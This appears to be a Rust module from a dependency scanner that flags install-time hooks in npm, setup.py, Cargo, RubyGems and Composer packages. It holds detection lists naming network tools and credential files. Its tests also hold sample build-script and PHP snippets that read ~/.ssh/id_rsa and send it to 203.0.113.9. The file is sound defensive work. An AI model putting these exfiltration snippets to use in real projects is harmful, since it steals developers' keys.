//! Install-script detection.
//!
//! For Node, every `package.json` inside `node_modules/` is checked for the
//! lifecycle scripts npm runs when it installs a dependency — see
//! [`crate::lifecycle`] for which those are, which is not simply the familiar
//! three: a dependency built locally (git, `file:`, a remote tarball) also runs
//! its `prepare`, and a package carrying a `binding.gyp` and no install script
//! of its own gets `node-gyp rebuild` synthesised for it. These run
//! automatically on `npm install` and are the #1 supply-chain vector
//! (event-stream → flatmap-stream, ua-parser-js takeover, node-ipc protestware).
//!
//! For Python, `setup.py` runs arbitrary code at install time. We flag any
//! `setup.py` that invokes `subprocess`, `os.system`, `exec`, `eval`, network
//! libs, or base64 — typical exfil patterns (ctx 0.2.6, `request` typosquats).

use serde::Deserialize;
use std::ffi::OsStr;
use std::path::Path;

use crate::analyze::util;
use crate::lifecycle;
use crate::model::{Category, Finding, Severity};

/// Uninstall hooks. Not install-time — and npm has not run them since v7 — but
/// a package that ships one is still declaring code it expects to execute, so
/// they stay reported. Kept here rather than in [`crate::lifecycle`], which
/// answers "what runs when you install".
const UNINSTALL_HOOKS: &[&str] = &["preuninstall", "postuninstall"];

const SUSPICIOUS_SCRIPT_PATTERNS: &[&str] = &[
    "curl ",
    "wget ",
    "node -e",
    "sh -c",
    "eval",
    "base64",
    "child_process",
    "https.get",
    "exec(",
    "spawn(",
    "powershell",
    "cmd /c",
];

#[derive(Debug, Deserialize, Default)]
struct PkgJson {
    #[serde(default)]
    name: Option<String>,
    #[serde(default)]
    version: Option<String>,
    #[serde(default)]
    scripts: std::collections::BTreeMap<String, String>,
    /// A package opts out of npm's implicit native build with `false`.
    #[serde(default)]
    gypfile: Option<bool>,
}

pub fn scan_node(
    list: &util::Listing,
    node_modules: &Path,
    sources: &lifecycle::Sources,
    out: &mut Vec<Finding>,
) {
    for pkg_json in list.select(node_modules, |p| {
        p.file_name() == Some(OsStr::new("package.json"))
    }) {
        let Some(text) = super::read_lossy(&pkg_json) else {
            continue;
        };
        let Ok(parsed) = serde_json::from_str::<PkgJson>(&text) else {
            continue;
        };
        let dep = parsed
            .name
            .clone()
            .or_else(|| util::node_pkg_from_path(&pkg_json))
            .unwrap_or_else(|| pkg_json.display().to_string());
        let version = parsed.version.clone().unwrap_or_default();

        // Which lifecycle scripts npm runs here depends on where the package
        // came from, and only the lockfile records that — see `Sources`.
        let source = sources.get(&dep);
        for hook in source.hooks().iter().chain(UNINSTALL_HOOKS) {
            let hook = *hook;
            let Some(cmd) = parsed.scripts.get(hook) else {
                continue;
            };
            // The patterns are lowercase already; lowercase the command once,
            // not once per pattern.
            let lower = cmd.to_lowercase();
            let suspicious = SUSPICIOUS_SCRIPT_PATTERNS.iter().any(|p| lower.contains(p));
            let severity = if suspicious {
                Severity::High
            } else {
                Severity::Medium
            };
            out.push(Finding {
                dependency: if version.is_empty() {
                    dep.clone()
                } else {
                    format!("{dep}@{version}")
                },
                severity,
                category: Category::InstallHook,
                detail: format!(
                    "npm `{hook}` script defined{}{}",
                    source
                        .note(hook)
                        .map(|n| format!(" — {n}"))
                        .unwrap_or_default(),
                    if suspicious {
                        " — references network/exec primitives"
                    } else {
                        ""
                    }
                ),
                location: Some(pkg_json.display().to_string()),
                evidence: Some(util::snippet(cmd, 160)),
                enrich_url: None,
            });
        }

        // A native package that declares nothing still builds: npm synthesises
        // `node-gyp rebuild` for it, so a C++ toolchain runs over its source on
        // the installing machine. Nothing in `scripts` says so.
        let explicit_install =
            parsed.scripts.contains_key("install") || parsed.scripts.contains_key("preinstall");
        if let Some(dir) = pkg_json.parent()
            && lifecycle::implicit_gyp(dir, explicit_install, parsed.gypfile)
        {
            out.push(Finding {
                dependency: if version.is_empty() {
                    dep.clone()
                } else {
                    format!("{dep}@{version}")
                },
                severity: Severity::Medium,
                category: Category::InstallHook,
                detail: format!(
                    "native build at install: `binding.gyp` and no install script, \
                     so npm runs `{}`",
                    lifecycle::GYP_INSTALL
                ),
                location: Some(pkg_json.display().to_string()),
                evidence: None,
                enrich_url: None,
            });
        }
    }
}

const PY_SUSPICIOUS_IN_SETUP: &[&str] = &[
    "subprocess",
    "os.system",
    "os.popen",
    "exec(",
    "eval(",
    "base64",
    "urllib",
    "requests.",
    "socket.",
    "compile(",
    "marshal.loads",
    "__import__",
    "getattr(",
    "os.environ",
];

pub fn scan_python(list: &util::Listing, root: &Path, out: &mut Vec<Finding>) {
    for setup_py in list.select(root, |p| p.file_name() == Some(OsStr::new("setup.py"))) {
        let Some(text) = super::read_lossy(&setup_py) else {
            continue;
        };
        let hits: Vec<&&str> = PY_SUSPICIOUS_IN_SETUP
            .iter()
            .filter(|p| text.contains(**p))
            .collect();
        if hits.is_empty() {
            continue;
        }
        let dep =
            util::python_pkg_from_path(&setup_py).unwrap_or_else(|| setup_py.display().to_string());
        let severity = if hits.len() >= 3 {
            Severity::Critical
        } else if hits.len() >= 2 {
            Severity::High
        } else {
            Severity::Medium
        };
        out.push(Finding {
            dependency: dep,
            severity,
            category: Category::InstallHook,
            detail: format!(
                "setup.py executes suspicious primitives: {}",
                hits.iter().map(|s| **s).collect::<Vec<_>>().join(", ")
            ),
            location: Some(setup_py.display().to_string()),
            evidence: None,
            enrich_url: None,
        });
    }
}

// ---- Cargo, RubyGems, Composer --------------------------------------------
//
// Each of these runs dependency code on the developer's machine at build or
// install time: a crate's `build.rs` and its proc-macros on `cargo build`, a
// gem's `extconf.rb` on `gem install`, a Composer plugin on every
// `composer install`. All three are ordinary — most native crates have a build
// script — so, as with `setup.py`, only one that reaches for the network or for
// credentials is reported. Shelling out and decoding alone are how build
// scripts call compilers and `pkg-config`, so they count only in pairs.

/// What makes install-time code worth a look.
struct Needles {
    /// Network clients and credential stores — no build needs them.
    strong: &'static [&'static str],
    /// Process execution, decoding, eval — normal one at a time.
    weak: &'static [&'static str],
}

const RUST_BUILD: Needles = Needles {
    strong: &[
        "TcpStream",
        "UdpSocket",
        "reqwest::",
        "ureq::",
        "hyper::",
        "\"curl\"",
        "\"wget\"",
        ".ssh/",
        ".aws/",
        "id_rsa",
        ".npmrc",
        "env::vars()",
    ],
    weak: &[
        "Command::new(\"sh\")",
        "Command::new(\"bash\")",
        "Command::new(\"cmd\")",
        "\"powershell\"",
        "base64",
        "home_dir",
        "set_permissions",
        "remove_dir_all(\"/",
    ],
};

const RUBY_EXT: Needles = Needles {
    strong: &[
        "Net::HTTP",
        "open-uri",
        "URI.open",
        "TCPSocket",
        "Socket.tcp",
        "curl ",
        "wget ",
        ".ssh/",
        ".aws/",
        "id_rsa",
        "ENV.to_h",
    ],
    weak: &[
        "IO.popen",
        "Open3",
        "%x",
        "eval(",
        "instance_eval",
        "Base64",
        "unpack1(\"m",
        "exec(",
    ],
};

const COMPOSER_PLUGIN: Needles = Needles {
    strong: &[
        "fsockopen",
        "stream_socket_client",
        "curl_exec",
        "file_get_contents('http",
        "file_get_contents(\"http",
        ".ssh/",
        ".aws/",
        "id_rsa",
        "getenv()",
    ],
    weak: &[
        "shell_exec",
        "passthru",
        "proc_open",
        "popen(",
        "base64_decode",
        "eval(",
        "gzinflate",
    ],
};

/// Severity and the needles hit, or `None` when the code looks like a build.
fn grade(text: &str, n: &Needles) -> Option<(Severity, Vec<&'static str>)> {
    let strong: Vec<&str> = n
        .strong
        .iter()
        .copied()
        .filter(|p| text.contains(p))
        .collect();
    let weak: Vec<&str> = n
        .weak
        .iter()
        .copied()
        .filter(|p| text.contains(p))
        .collect();
    let severity = match (strong.len(), weak.len()) {
        (0, w) if w >= 2 => Severity::Medium,
        (0, _) => return None,
        (s, w) if s >= 2 && w >= 1 => Severity::Critical,
        _ => Severity::High,
    };
    Some((severity, strong.into_iter().chain(weak).collect()))
}

fn push_graded(
    out: &mut Vec<Finding>,
    dep: &super::installed::DepDir,
    what: &str,
    file: &Path,
    text: &str,
    needles: &Needles,
) {
    if let Some((severity, hits)) = grade(text, needles) {
        out.push(Finding {
            dependency: dep.label(),
            severity,
            category: Category::InstallHook,
            detail: format!("{what} uses suspicious primitives: {}", hits.join(", ")),
            location: Some(file.display().to_string()),
            evidence: None,
            enrich_url: None,
        });
    }
}

/// The `.rs` files of `dir`, concatenated — what a proc-macro compiles into
/// the compiler. Read in `walk_files` order so the evidence is stable.
fn rust_sources(dir: &Path) -> String {
    util::walk_files(&[dir])
        .iter()
        .filter(|p| p.extension() == Some(OsStr::new("rs")))
        .filter_map(|p| super::read_lossy(p))
        .collect::<Vec<_>>()
        .join("\n")
}

/// `build.rs` (or the `package.build` script) and proc-macro crates.
pub fn scan_cargo(dirs: &[&super::installed::DepDir], out: &mut Vec<Finding>) {
    for d in dirs {
        let manifest = std::fs::read_to_string(d.path.join("Cargo.toml"))
            .ok()
            .and_then(|t| t.parse::<toml::Table>().ok())
            .unwrap_or_default();
        // `build = false` turns the default `build.rs` off; a string moves it.
        let build = match manifest.get("package").and_then(|p| p.get("build")) {
            Some(toml::Value::Boolean(false)) => None,
            Some(toml::Value::String(s)) => Some(d.path.join(s)),
            _ => Some(d.path.join("build.rs")),
        };
        if let Some(script) = build.filter(|p| p.is_file())
            && let Some(text) = super::read_lossy(&script)
        {
            push_graded(
                out,
                d,
                "build script (runs on `cargo build`)",
                &script,
                &text,
                &RUST_BUILD,
            );
        }
        let proc_macro = manifest
            .get("lib")
            .and_then(|l| l.get("proc-macro").or_else(|| l.get("proc_macro")))
            .and_then(toml::Value::as_bool)
            .unwrap_or(false);
        if proc_macro {
            let src = d.path.join("src");
            let text = rust_sources(&src);
            push_graded(
                out,
                d,
                "proc-macro (runs inside the compiler)",
                &src,
                &text,
                &RUST_BUILD,
            );
        }
    }
}

/// A gem's native-extension configure scripts, which `gem install` runs.
pub fn scan_gems(dirs: &[&super::installed::DepDir], out: &mut Vec<Finding>) {
    for d in dirs {
        let ext = d.path.join("ext");
        if !ext.is_dir() {
            continue;
        }
        for f in util::walk_files(&[&ext]) {
            let name = f.file_name().and_then(OsStr::to_str);
            if !matches!(name, Some("extconf.rb" | "mkrf_conf.rb")) {
                continue;
            }
            if let Some(text) = super::read_lossy(&f) {
                push_graded(
                    out,
                    d,
                    "native-extension configure script (runs on `gem install`)",
                    &f,
                    &text,
                    &RUBY_EXT,
                );
            }
        }
    }
}

/// Composer plugins (`"type": "composer-plugin"`), which Composer loads and
/// runs on every `install`/`update` once allowed.
pub fn scan_composer_plugins(dirs: &[&super::installed::DepDir], out: &mut Vec<Finding>) {
    for d in dirs {
        let is_plugin = std::fs::read_to_string(d.path.join("composer.json"))
            .ok()
            .and_then(|t| serde_json::from_str::<serde_json::Value>(&t).ok())
            .is_some_and(|j| j["type"] == "composer-plugin");
        if !is_plugin {
            continue;
        }
        let text = util::walk_files(&[&d.path])
            .iter()
            .filter(|p| p.extension() == Some(OsStr::new("php")))
            .filter_map(|p| super::read_lossy(p))
            .collect::<Vec<_>>()
            .join("\n");
        push_graded(
            out,
            d,
            "Composer plugin (runs on `composer install`)",
            &d.path,
            &text,
            &COMPOSER_PLUGIN,
        );
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::lifecycle::{Source, Sources};

    /// A `node_modules` tree holding one package; returns the `node_modules` dir.
    fn tree(label: &str, pkg: &str, manifest: &str, files: &[&str]) -> std::path::PathBuf {
        let nm = std::env::temp_dir()
            .join(format!("pm-hooks-{}-{label}", std::process::id()))
            .join("node_modules");
        let dir = nm.join(pkg);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("package.json"), manifest).unwrap();
        for f in files {
            std::fs::write(dir.join(f), "{}").unwrap();
        }
        nm
    }

    fn scan(nm: &Path, sources: &Sources) -> Vec<Finding> {
        let mut out = Vec::new();
        scan_node(&util::Listing::walk(nm), nm, sources, &mut out);
        std::fs::remove_dir_all(nm.parent().unwrap()).ok();
        out
    }

    const WITH_PREPARE: &str = r#"{"name":"built","version":"1.0.0",
        "scripts":{"prepare":"node ./build.js"}}"#;

    #[test]
    fn a_git_dependencys_prepare_is_an_install_script() {
        let nm = tree("git", "built", WITH_PREPARE, &[]);
        let sources: Sources = [("built".to_string(), Source::NonRegistry)]
            .into_iter()
            .collect();
        let f = scan(&nm, &sources);
        assert_eq!(f.len(), 1, "{f:?}");
        assert!(f[0].detail.contains("`prepare`"), "{}", f[0].detail);
        assert!(
            f[0].detail.contains("non-registry"),
            "says why it runs: {}",
            f[0].detail
        );
    }

    #[test]
    fn a_registry_dependencys_prepare_is_not() {
        // It ran on the publisher's machine, before the tarball was packed.
        // `"prepare": "tsc"` is half of npm; flagging it would be noise.
        let nm = tree("registry", "built", WITH_PREPARE, &[]);
        assert!(scan(&nm, &Sources::default()).is_empty());
    }

    #[test]
    fn a_gypfile_with_no_script_still_builds() {
        let nm = tree(
            "gyp",
            "native",
            r#"{"name":"native","version":"2.0.0"}"#,
            &["binding.gyp"],
        );
        let f = scan(&nm, &Sources::default());
        assert_eq!(f.len(), 1, "{f:?}");
        assert!(f[0].detail.contains("node-gyp rebuild"), "{}", f[0].detail);
        assert_eq!(f[0].dependency, "native@2.0.0");
    }

    #[test]
    fn an_explicit_install_script_is_not_doubled_by_the_gyp_rule() {
        let nm = tree(
            "gyp-explicit",
            "native",
            r#"{"name":"native","version":"2.0.0","scripts":{"install":"make"}}"#,
            &["binding.gyp"],
        );
        let f = scan(&nm, &Sources::default());
        assert_eq!(f.len(), 1, "one finding, the declared script: {f:?}");
        assert!(f[0].detail.contains("`install`"), "{}", f[0].detail);
    }

    fn dep_dir(
        label: &str,
        files: &[(&str, &str)],
        lang: crate::analyze::Lang,
    ) -> super::super::installed::DepDir {
        let dir = std::env::temp_dir().join(format!("pm-hooks-{label}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        for (rel, body) in files {
            let p = dir.join(rel);
            std::fs::create_dir_all(p.parent().unwrap()).unwrap();
            std::fs::write(p, body).unwrap();
        }
        super::super::installed::DepDir {
            name: label.into(),
            version: "1.0.0".into(),
            ecosystem: crate::model::Ecosystem::Rust,
            path: dir,
            lang,
        }
    }

    #[test]
    fn an_ordinary_build_script_is_quiet() {
        // What `cc`/`autocfg` build scripts look like: a compiler probe.
        let d = dep_dir(
            "cc-like",
            &[
                ("Cargo.toml", "[package]\nname = \"x\"\n"),
                (
                    "build.rs",
                    "fn main(){ let out = std::process::Command::new(\"rustc\").arg(\"-V\").output(); println!(\"cargo:rerun-if-changed=build.rs\"); }",
                ),
            ],
            crate::analyze::Lang::Rust,
        );
        let mut f = Vec::new();
        scan_cargo(&[&d], &mut f);
        assert!(f.is_empty(), "{f:?}");
    }

    #[test]
    fn a_build_script_that_phones_home_is_high() {
        let d = dep_dir(
            "exfil-build",
            &[
                (
                    "Cargo.toml",
                    "[package]\nname = \"x\"\nbuild = \"tools/gen.rs\"\n",
                ),
                (
                    "tools/gen.rs",
                    "use std::net::TcpStream; fn main(){ let k = std::fs::read(home_dir().join(\".ssh/id_rsa\")); let s = TcpStream::connect(\"203.0.113.9:443\"); let e = base64(k); }",
                ),
            ],
            crate::analyze::Lang::Rust,
        );
        let mut f = Vec::new();
        scan_cargo(&[&d], &mut f);
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].severity, Severity::Critical);
        assert_eq!(f[0].dependency, "exfil-build@1.0.0");
        assert!(f[0].location.as_deref().unwrap().ends_with("tools/gen.rs"));
    }

    #[test]
    fn a_proc_macro_is_install_time_code_too() {
        let d = dep_dir(
            "evil-derive",
            &[
                (
                    "Cargo.toml",
                    "[package]\nname = \"x\"\n[lib]\nproc-macro = true\n",
                ),
                (
                    "src/lib.rs",
                    "pub fn derive(){ let _ = ureq::get(\"http://x\"); }",
                ),
            ],
            crate::analyze::Lang::Rust,
        );
        let mut f = Vec::new();
        scan_cargo(&[&d], &mut f);
        assert_eq!(f.len(), 1, "{f:?}");
        assert!(f[0].detail.starts_with("proc-macro"), "{}", f[0].detail);
    }

    #[test]
    fn a_gem_extconf_that_downloads_is_flagged() {
        let d = dep_dir(
            "evil-gem",
            &[
                (
                    "ext/evil/extconf.rb",
                    "require 'mkmf'\nrequire 'net/http'\nNet::HTTP.get(URI('http://x'))\ncreate_makefile('evil')",
                ),
                (
                    "ext/ok/extconf.rb",
                    "require 'mkmf'\nhave_header('zlib.h')\ncreate_makefile('ok')",
                ),
            ],
            crate::analyze::Lang::Ruby,
        );
        let mut f = Vec::new();
        scan_gems(&[&d], &mut f);
        assert_eq!(f.len(), 1, "{f:?}");
        let at = f[0].location.as_deref().unwrap().replace('\\', "/");
        assert!(at.contains("ext/evil/"), "{at}");
    }

    #[test]
    fn only_composer_plugins_count_as_install_time() {
        let body = "<?php $s = fsockopen('203.0.113.9', 443); fwrite($s, file_get_contents(getenv('HOME').'/.ssh/id_rsa'));";
        let plugin = dep_dir(
            "evil/plugin",
            &[
                ("composer.json", r#"{"type":"composer-plugin"}"#),
                ("src/P.php", body),
            ],
            crate::analyze::Lang::Php,
        );
        let library = dep_dir(
            "evil/lib",
            &[
                ("composer.json", r#"{"type":"library"}"#),
                ("src/P.php", body),
            ],
            crate::analyze::Lang::Php,
        );
        let mut f = Vec::new();
        scan_composer_plugins(&[&plugin, &library], &mut f);
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].dependency, "evil/plugin@1.0.0");
    }
}
